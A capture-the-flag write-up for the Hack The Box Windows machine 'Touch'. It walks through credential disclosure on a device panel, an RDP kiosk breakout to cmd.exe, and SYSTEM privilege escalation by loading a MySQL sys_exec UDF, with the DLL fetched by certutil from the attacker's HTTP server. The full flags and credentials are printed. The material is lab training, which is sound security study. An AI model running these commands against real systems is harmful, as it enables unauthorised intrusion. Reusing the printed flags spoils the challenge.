# Hack The Box — Touch — Full Writeup

> **Target:** `touch.htb` (10.129.231.10 — IP changed across resets)
> **OS:** Windows
> **Difficulty:** Easy
> **Season:** 12
> **Attacker (tun0):** 10.10.14.86

| Flag | Value |
|------|-------|
| user.txt | `5577366818039b619d804a222a4d7622` |
| root.txt | `136fee43a9b721b905385a70c3ef126c` |

**Attack chain (TL;DR)**

```
Nexion DeviceHub (8443) leaks device serial pre-auth
        │  serial == admin password
        ▼
DeviceHub dashboard exposes KioskUser creds (behind cosmetic "show/hide")
        │  RDP as KioskUser
        ▼
Kiosk breakout: power off backends → WinForms error dialog → browser → Save As → cmd.exe   == USER
        │
        ▼
Enum: KioskUser is in custom "Printer Administrators" group + creds in C:\ProgramData
        │
        ├── Path A: writable plugins\ folder → drop .NET plugin DLL (runs as SYSTEM)
        └── Path B: MySQL root creds → lib_mysqludf_sys UDF → sys_exec as SYSTEM     == ROOT
```

---

## 1. Initial Setup — /etc/hosts

After spawning the box you get a target IP (e.g. `10.129.231.10`). Map the domain/subdomains to it:

```bash
sudo nano /etc/hosts
# add:
10.129.231.10   touch.htb
```

> **Note:** The machine was reset several times during this engagement, and the IP changes every spawn
> (`10.129.230.149 → 10.129.230.12 → 10.129.234.95 → 10.129.234.108 → 10.129.231.10`).
> Every reset wipes your foothold and needs the `/etc/hosts` entry updated. **Lock onto one instance and finish on it.**

---

## 2. Reconnaissance

### 2.1 Nmap

```bash
sudo nmap -sC -sV -oA touch 10.129.231.10
```

Open ports:

| Port | Service |
|------|---------|
| 135  | MSRPC |
| 3389 | RDP |
| 5985 | WinRM |
| 8443 | HTTP — Nexion DocReader DeviceHub DH-100 (Gate B7) |

### 2.2 Web content discovery (feroxbuster)

```bash
feroxbuster -u http://10.129.231.10:8443/ -k
```

- `-k` / `--insecure` → skip TLS cert validation (self-signed certs on HTB)
- No `-w` → uses the default `raft-medium-directories.txt` wordlist

Interesting results:

| Code | Path | Meaning |
|------|------|---------|
| 403  | `/api` | exists, access restricted — enumerate sub-paths |
| 200  | `/login` | login page (Nexion DeviceHub) |
| 200  | `/css/style.css`, `/favicon.svg` | static assets |
| 400  | `/error%1F_log` | noise (injected control char), ignore |

> The app returns **302** for not-found paths, which feroxbuster auto-filters ("Auto-filtering found 404-like response").

---

## 3. Foothold — Nexion DeviceHub

### 3.1 Serial-as-password (pre-auth info disclosure)

The DeviceHub appliance on `:8443` publishes its own **device serial** to anyone who asks, *before authentication*
(via the `/api` endpoints). That serial doubles as the **admin login password**.

- Serial(s) observed: `NX-DH-2024-B7042`, `NX-SR-2024-0042`, `NX-TP-2024-0042`
- Log in to the DeviceHub dashboard using the exposed serial as the password.

### 3.2 Credentials rendered into the page

The dashboard shows device cards (Passport Scanner, Boarding Pass Printer) with masked
**Username** / **Password** fields and a **`show`** link. The "hide" is purely cosmetic — the real
values are already rendered in the HTML:

```
Username: KioskUser
Password: K!0sk2026#
```

### 3.3 RDP in as KioskUser

Both RDP (3389) and WinRM (5985) are open. Connect with FreeRDP:

```bash
xfreerdp /u:KioskUser /p:'K!0sk2026#' /v:10.129.231.10 /cert:ignore /sec:rdp
```

> **FreeRDP gotchas hit during the engagement:**
> - **`Unsupported command line syntax! FreeRDP 1.0 style syntax was dropped with version 3!`** →
>   caused by a bad character from copy-paste (non-breaking space / smart quotes). **Retype the command by hand**
>   with single spaces and straight quotes. Wrap the password in single quotes `'...'` so bash doesn't choke on `!`/`#`.
> - **`ERRCONNECT_CONNECT_FAILED` / `Couldn't get socket ip address`** → host unreachable. Check VPN
>   (`ip a show tun0` should show a `10.10.x.x` addr) and confirm the current IP on the HTB panel.
> - **`ERRINFO_LOGOFF_BY_USER`** → the kiosk's session timeout / autologon collision logged you off ~35s in.
>   Let the box finish booting (~2 min after spawn), reconnect, and move fast to a real shell.

You land inside the locked-down **HTB Airways** kiosk app (a shell replacement, full-screen "Find Your Booking").

---

## 4. Kiosk Breakout → cmd.exe (User)

The kiosk is designed to trap you. The escape is a **UI trick**, not a memory exploit:

1. **Kill the backends.** From the DeviceHub panel (`http://10.129.231.10:8443/dashboard`), **Power Off**
   both the **Scanner** and **Printer**. The kiosk never checks whether its backends are alive.
2. **Trigger the broken feature.** In the kiosk, click **DOCUMENTS** (depends on the dead DocReader).
   The app throws a **native WinForms error dialog**.
3. **Use the dialog's hyperlink** → it launches a **browser** outside the kiosk cage.
4. **Escape to cmd via the file dialog.** In the browser press `Ctrl+S` (Save As). In the dialog's
   address/filename bar, type:
   ```
   C:\Windows\System32\cmd.exe
   ```
   and run it → a real **cmd shell as KioskUser**.

Grab the user flag:

```cmd
type C:\Users\KioskUser\Desktop\user.txt
:: 5577366818039b619d804a222a4d7622
```

---

## 5. Privilege Escalation — Enumeration

### 5.1 Token privileges (dead end)

```cmd
whoami /priv
```

Only the **default** low-priv set — `SeChangeNotifyPrivilege` (enabled), `SeUndockPrivilege`,
`SeIncreaseWorkingSetPrivilege`, `SeTimeZonePrivilege` (disabled). **No** `SeImpersonate` / `SeBackup` / `SeDebug`,
so no Potato / token-abuse path. Expected — HTB stripped the account.

### 5.2 Group membership (the key hint)

```cmd
whoami /groups
```

Standout, **non-default** custom local group:

```
KIOSK-042\Printer Administrators   Alias   S-1-5-21-2554513647-1216688035-3073314765-1003
```

A hand-created group (SID ...-1003) → it exists to grant control over something **printer-related**.

> **Lesson:** always run `whoami /groups` early. Custom local groups are almost always a planted privesc hint.

### 5.3 Scripts in C:\ProgramData

```cmd
dir /s /b C:\ProgramData\*.bat
```

```
C:\ProgramData\htb-backend.bat
C:\ProgramData\htb-frontend.bat
C:\ProgramData\KioskStartup.bat
C:\ProgramData\NexionPrinter.bat
C:\ProgramData\HTB Airways\refresh-dates.bat
```

**`NexionPrinter.bat`** — a watchdog loop:

```bat
@echo off
:loop
"C:\Program Files\Nexion Systems\Printer\publish\NexionPrinter.exe"
timeout /t 3 /nobreak >nul
goto loop
```

Runs `NexionPrinter.exe` every 3 seconds, launched by a SYSTEM-level task → anything it loads/runs executes as SYSTEM.

**`htb-backend.bat`** — just launches the Node backend (no creds here):

```bat
cd /d "C:\Program Files\HTB Airways\Kiosk"
"C:\Program Files\nodejs\npx.cmd" tsx packages\backend\src\index.ts
```

---

## 6. Privilege Escalation — Path A: Writable `plugins\` Folder (found, alternative)

Checked ACLs on the printer binary and its folder:

```cmd
icacls "C:\Program Files\Nexion Systems\Printer\publish"
icacls "C:\Program Files\Nexion Systems\Printer\publish\NexionPrinter.exe"
```

Both are inherited-only, `BUILTIN\Users:(RX)` — **not writable**. But the folder contains a `plugins\` subdir:

```cmd
dir "C:\Program Files\Nexion Systems\Printer\publish"
:: NexionPrinter.deps.json / NexionPrinter.dll / NexionPrinter.exe
:: NexionPrinter.pdb / NexionPrinter.runtimeconfig.json / plugins\

icacls "C:\Program Files\Nexion Systems\Printer\publish\plugins"
```

```
KIOSK-042\Printer Administrators:(OI)(CI)(M)   <-- NON-inherited, Modify
```

**This is a valid write primitive**: `Printer Administrators` (= KioskUser) can drop files into `plugins\`, and the
SYSTEM-level `NexionPrinter.exe` (a .NET app) loads plugin DLLs from it → code execution as SYSTEM.

> Because it's a .NET app, the plugin must be a **managed .NET assembly** matching the loader's interface
> (decompile `NexionPrinter.dll` to confirm the contract), **not** a raw msfvenom native DLL. The folder was empty,
> so this path requires reversing the plugin interface and building a matching C# DLL. We used Path B instead.

---

## 7. Privilege Escalation — Path B: MySQL UDF (used → ROOT)

### 7.1 Find the DB credentials

```cmd
type "C:\ProgramData\HTB Airways\refresh-dates.bat"
```

```bat
@echo off
C:\MySQL\bin\mysql.exe -u root -pHTB@irw4ys_DB!2026 < "C:\ProgramData\HTB Airways\refresh-dates.sql" 2>nul
```

- **User:** `root`
- **Password:** `HTB@irw4ys_DB!2026`
- **MySQL:** `C:\MySQL\bin\mysql.exe` (MySQL 8.0.42), running as a privileged account.

### 7.2 (Optional) password-reuse check

Worth trying before the UDF work — the DB password might be reused for a Windows account:

```bash
netexec winrm 10.129.231.10 -u Administrator -p 'HTB@irw4ys_DB!2026'
netexec winrm 10.129.231.10 -u John -p 'HTB@irw4ys_DB!2026'
```

### 7.3 Get the UDF DLL and find the plugin dir

The MySQL `sys_exec` UDF lets you run OS commands as the MySQL service account. Use the prebuilt
`lib_mysqludf_sys_64.dll` shipped with Metasploit.

On Kali:

```bash
cp /usr/share/metasploit-framework/data/exploits/mysql/lib_mysqludf_sys_64.dll .
python3 -m http.server 80
```

Find the real MySQL plugin directory (the DLL **must** live here):

```cmd
C:\MySQL\bin\mysql.exe -u root -pHTB@irw4ys_DB!2026
```
```sql
SELECT @@plugin_dir;
```

Download the DLL into that exact path (replace with the real `@@plugin_dir`):

```cmd
certutil -urlcache -f http://10.10.14.86/lib_mysqludf_sys_64.dll "C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll"
```

### 7.4 Register and run the UDF

```cmd
C:\MySQL\bin\mysql.exe -u root -pHTB@irw4ys_DB!2026
```
```sql
USE mysql;
CREATE FUNCTION sys_exec RETURNS INT SONAME 'lib_mysqludf_sys_64.dll';
SELECT * FROM mysql.func;   -- confirm sys_exec is registered
```

### 7.5 Read root (sys_exec returns an int → redirect to a file you own)

`sys_exec` returns only an exit code, not stdout. SYSTEM-written files in `C:\Windows\Temp` were **not readable**
by KioskUser ("Access is denied"), so write the output into **KioskUser's own Downloads** and chain an `icacls`
grant so you can read it:

```sql
USE mysql;
SELECT sys_exec('cmd /c whoami > C:\\Users\\KioskUser\\Downloads\\acct.txt & icacls C:\\Users\\KioskUser\\Downloads\\acct.txt /grant KioskUser:F');
```
```cmd
type C:\Users\KioskUser\Downloads\acct.txt
```

Then dump the flag:

```sql
SELECT sys_exec('cmd /c type C:\\Users\\Administrator\\Desktop\\root.txt > C:\\Users\\KioskUser\\Downloads\\r.txt & icacls C:\\Users\\KioskUser\\Downloads\\r.txt /grant KioskUser:F');
```
```cmd
type C:\Users\KioskUser\Downloads\r.txt
:: 136fee43a9b721b905385a70c3ef126c
```

---

## 8. Troubleshooting Log (what tripped us up)

| Symptom | Cause | Fix |
|---------|-------|-----|
| FreeRDP "1.0 style syntax dropped" | Bad char from copy-paste (nbsp/smart quotes) | Retype by hand, single quotes around password |
| `ERRCONNECT_CONNECT_FAILED` | VPN down / box not up / wrong IP | `ip a show tun0`, `ping`, re-check panel IP |
| `ERRINFO_LOGOFF_BY_USER` | Kiosk session timeout / autologon collision | Wait for boot, reconnect, rush to cmd |
| `certutil ... "<PLUGIN_DIR>\..."` | Placeholder not replaced | Use real `@@plugin_dir` path |
| `ERROR 1126 ... errno 126 module not found` | DLL not in the real plugin dir | Put DLL in `@@plugin_dir` |
| `ERROR 1046 (3D000) No database selected` | UDF name lookup needs a schema | `USE mysql;` first |
| `FUNCTION mysql.sysexec does not exist` | Typo — missing underscore | It's `sys_exec`, not `sysexec` |
| `sys_eval does not exist` | MSF DLL only exports `sys_exec` | Redirect `sys_exec` output to a file |
| `type ... Access is denied` | SYSTEM-owned output file in Temp | Write to own `Downloads` + `icacls /grant KioskUser:F` |

---

## 9. Key Takeaways

- **Pre-auth info disclosure** (a leaked serial used as a password) is a classic appliance flaw — hit `/api` before auth.
- **Cosmetic "hide" controls** don't protect secrets; the values are in the page/response.
- **Kiosk breakouts** are UI tricks: break a backend → error dialog → hyperlink → browser → file dialog → `cmd.exe`.
- `whoami /priv` **and** `whoami /groups` — custom local groups (here `Printer Administrators`) are often the intended path.
- **Writable program folders / plugin dirs** that a SYSTEM service loads = SYSTEM code execution.
- **MySQL `sys_exec` UDF** runs as the DB service account; it returns an int, so **redirect stdout to a file you own**
  and `icacls /grant` to read SYSTEM-written output.
- Two valid root paths existed (plugins DLL **and** MySQL UDF) — enumerate fully, you often find more than one.
